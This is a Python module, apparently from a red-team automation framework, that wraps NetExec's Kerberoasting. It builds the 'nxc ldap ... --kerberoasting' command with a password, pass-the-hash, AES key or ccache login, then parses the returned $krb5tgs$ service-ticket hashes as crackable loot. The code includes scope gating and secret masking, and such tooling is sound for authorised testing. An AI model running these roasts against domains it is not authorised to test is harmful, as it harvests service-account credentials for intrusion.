"""Typed wrapper around NetExec's Kerberoasting: authenticated SPN-ticket roasting.

Kerberoasting (MITRE ATT&CK T1558.003) asks a domain controller, as any authenticated
user, for a service ticket (TGS) for each account that has a Service Principal Name. Part
of each ticket is encrypted with the service account's password-derived key, so the reply
is an offline-crackable `$krb5tgs$` hash. A cracked service-account password is often a
route onward, which is why this is the authenticated sibling of the unauthenticated AS-REP
roast in netexec.py.

Unlike AS-REP roasting this needs a credential (any valid domain account), so it carries a
secret the way the SharpHound collector does: the login is resolved from the depot at run
time, masked in every logged or rendered command, and passed verbatim only to exec. It is
classified `intrusive`: requesting a TGS for every SPN is an active, noisy credential
attack against the KDC (not a passive read), so scope and the autonomy ceiling gate it hard.

Like the other tool modules this is DATA, not free-form: the request model is the allowlist,
every flag is a field, and the runner execs the argument vector with no shell. It does not
crack the hashes (an offline step) and writes nothing to the directory.
"""

from __future__ import annotations

import ipaddress
import re
from enum import Enum

from pydantic import BaseModel, ConfigDict, Field, field_validator, model_validator

from .ticketlogin import TicketLogin
from .logins import sam

from ..policy.scope import ActionClass

# Requesting a TGS for every SPN is an active credential attack against the KDC, not a read.
ACTION_CLASS = ActionClass.intrusive

MAX_HASHES = 20000

_SAFE_ARG = re.compile(r"^[A-Za-z0-9_.,:/@=-]+$")  # structural args only, never the secret
_CONTROL = re.compile(r"[\x00-\x1f\x7f]")
_HEX = re.compile(r"^[0-9a-fA-F]+$")
_FQDN = re.compile(
    r"^(?=.{1,253}$)[A-Za-z0-9_]([A-Za-z0-9_-]{0,61}[A-Za-z0-9_])?"
    r"(\.[A-Za-z0-9_]([A-Za-z0-9_-]{0,61}[A-Za-z0-9_])?)*$"
)
_USERNAME = re.compile(r"^[^@\s\\/:*?\"<>|\x00-\x1f]{1,256}(@[A-Za-z0-9_.-]{1,253})?$")
_LOOT_ID = re.compile(r"^[A-Za-z0-9_-]{1,64}$")
_SAM = re.compile(r"^[A-Za-z0-9._-]{1,64}\$?$")
_BLANK_LM = "aad3b435b51404eeaad3b435b51404ee"

# A TGS hash as NetExec / impacket emit it:
#   RC4 (etype 23):         $krb5tgs$23$*user$REALM$spn*$<checksum>$<edata>
#   AES-128/256 (17 / 18):  $krb5tgs$18$user$REALM$*spn*$<checksum>$<edata>
# Note the leading '*' before the account is present only on RC4/DES, not on AES128/AES256.
_KRB_TGS = re.compile(r"\$krb5tgs\$(?:\d+\$)?\*?([^$*\s]{1,64})\$([^$*\s]{1,253})\$", re.I)


class AuthMethod(str, Enum):
    auto = "auto"
    ntlm = "ntlm"
    kerberos = "kerberos"


class KerberoastRequest(TicketLogin):
    """A runnable roast: the DC to ask, the authenticating login, and exactly one secret."""

    model_config = ConfigDict(extra="forbid")

    domain: str
    username: str
    domain_controller: str  # IP or hostname; the plan's policy target
    # exactly one secret
    password: str | None = None
    nt_hash: str | None = None
    lm_hash: str | None = None
    aes_key: str | None = None
    use_ccache: bool = False

    auth_method: AuthMethod = AuthMethod.auto

    @field_validator("domain")
    @classmethod
    def _domain(cls, value: str) -> str:
        value = value.strip().rstrip(".").lower()
        if not _FQDN.match(value) or "." not in value:
            raise ValueError("domain must be a fully qualified AD domain, e.g. corp.example")
        return value

    @field_validator("username")
    @classmethod
    def _username(cls, value: str) -> str:
        value = value.strip()
        if not _USERNAME.match(value):
            raise ValueError("username: sAMAccountName or user@domain, no spaces or control characters")
        return value

    @field_validator("domain_controller")
    @classmethod
    def _dc(cls, value: str) -> str:
        value = value.strip()
        try:
            ipaddress.ip_address(value)
        except ValueError:
            if not _FQDN.match(value.rstrip(".")):
                raise ValueError("domain controller: an IP address or a hostname")
        return value

    @field_validator("password")
    @classmethod
    def _password(cls, value: str | None) -> str | None:
        if value is None:
            return None
        if _CONTROL.search(value) or not value:
            raise ValueError("password must not be empty or contain control characters")
        return value

    @field_validator("nt_hash", "lm_hash")
    @classmethod
    def _nt(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().lower()
        if len(value) != 32 or not _HEX.match(value):
            raise ValueError("hash must be 32 hex characters (one half of an LM:NT pair)")
        return value

    @field_validator("aes_key")
    @classmethod
    def _aes(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().lower()
        if len(value) not in (32, 64) or not _HEX.match(value):
            raise ValueError("aes_key must be 32 (AES-128) or 64 (AES-256) hex characters")
        return value

    @model_validator(mode="after")
    def _one_secret(self) -> KerberoastRequest:
        secrets = [self.password is not None, self.nt_hash is not None, self.aes_key is not None, self.use_ccache]
        if sum(secrets) != 1:
            raise ValueError("give exactly one of: password, nt_hash, aes_key, use_ccache (Kerberos ccache)")
        if self.lm_hash is not None and self.nt_hash is None:
            raise ValueError("lm_hash only pairs with nt_hash")
        return self

    def action_class(self) -> ActionClass:
        return ACTION_CLASS

    def _hashes(self) -> str:
        return f"{self.lm_hash or _BLANK_LM}:{self.nt_hash}"


class KerberoastSpec(BaseModel):
    """The persistable part of a roast: everything but the secret.

    The plan on disk and the evidence log never hold a credential, so the plan stores this
    and names a depot item (credential_id); the engine reveals the secret at run time and
    calls to_request(). domain_controller is the plan's policy target (scope + egress check it).
    """

    model_config = ConfigDict(extra="forbid")

    domain: str
    username: str
    credential_id: str
    domain_controller: str
    auth_method: AuthMethod = AuthMethod.auto

    _domain = field_validator("domain")(KerberoastRequest._domain.__func__)
    _username = field_validator("username")(KerberoastRequest._username.__func__)
    _dc = field_validator("domain_controller")(KerberoastRequest._dc.__func__)

    @field_validator("credential_id")
    @classmethod
    def _credential(cls, value: str) -> str:
        value = value.strip()
        if not _LOOT_ID.match(value):
            raise ValueError("credential_id must be a depot loot id")
        return value

    def action_class(self) -> ActionClass:
        return ACTION_CLASS

    def to_request(self, **secret) -> KerberoastRequest:
        return KerberoastRequest(
            domain=self.domain,
            username=self.username,
            domain_controller=self.domain_controller,
            auth_method=self.auth_method,
            **secret,
        )


def build_argv(req: KerberoastRequest, *, outfile: str | None = None, mask: bool = False) -> list[str]:
    """The exact argument vector for a NetExec Kerberoast. mask=True stars the secret.

    outfile: where NetExec should also write the hashes (the runner reads it back as well as
    stdout). The runner passes this list to exec (no shell), so the secret is passed verbatim.
    """
    stars = "********"
    argv = ["nxc", "ldap", req.domain_controller, "-u", sam(req.username), "-d", req.domain]
    if req.password is not None:
        argv += ["-p", stars if mask else req.password]
    elif req.nt_hash is not None:
        argv += ["-H", stars if mask else req._hashes()]
    elif req.aes_key is not None:
        argv += ["--aesKey", stars if mask else req.aes_key]
    else:  # use_ccache
        argv += ["--use-kcache"]
    argv += ["--kdcHost", req.domain_controller, "--kerberoasting"]
    argv += [outfile] if outfile else ["/dev/stdout"]

    # The secret and the runner-written outfile path are exempt from the structural-arg check
    # (the outfile is not caller input, and on Windows its path carries backslashes and a colon);
    # every other argument must be plain, safe characters.
    exempt = {req.password, req.aes_key, req._hashes() if req.nt_hash else None, stars, outfile}
    for arg in argv:
        if arg in exempt:
            continue
        if not _SAFE_ARG.match(arg):
            raise ValueError(f"refusing unsafe argument: {arg!r}")
    return argv


def render_command(req: KerberoastRequest) -> str:
    """Command line for the operator to run by hand, with the secret masked."""
    return " ".join(build_argv(req, mask=True))


def parse_kerberoast(text: str) -> list[dict]:
    """Pull TGS hashes out of a roast: one {account, realm, hash} per SPN account.

    The hash is the whole $krb5tgs$... token, ready for the depot as a crackable secret.
    Strict account filtering keeps a crafted SPN from smuggling anything through.
    """
    out: list[dict] = []
    seen: set[str] = set()
    for line in text.splitlines():
        line = line.strip()
        match = _KRB_TGS.search(line)
        if not match:
            continue
        account, realm = match.group(1), match.group(2)
        token = line[line.index("$krb5tgs$"):]
        if not _SAM.match(account) or token in seen:
            continue
        seen.add(token)
        out.append({"account": account, "realm": realm, "hash": token})
        if len(out) >= MAX_HASHES:
            break
    return out
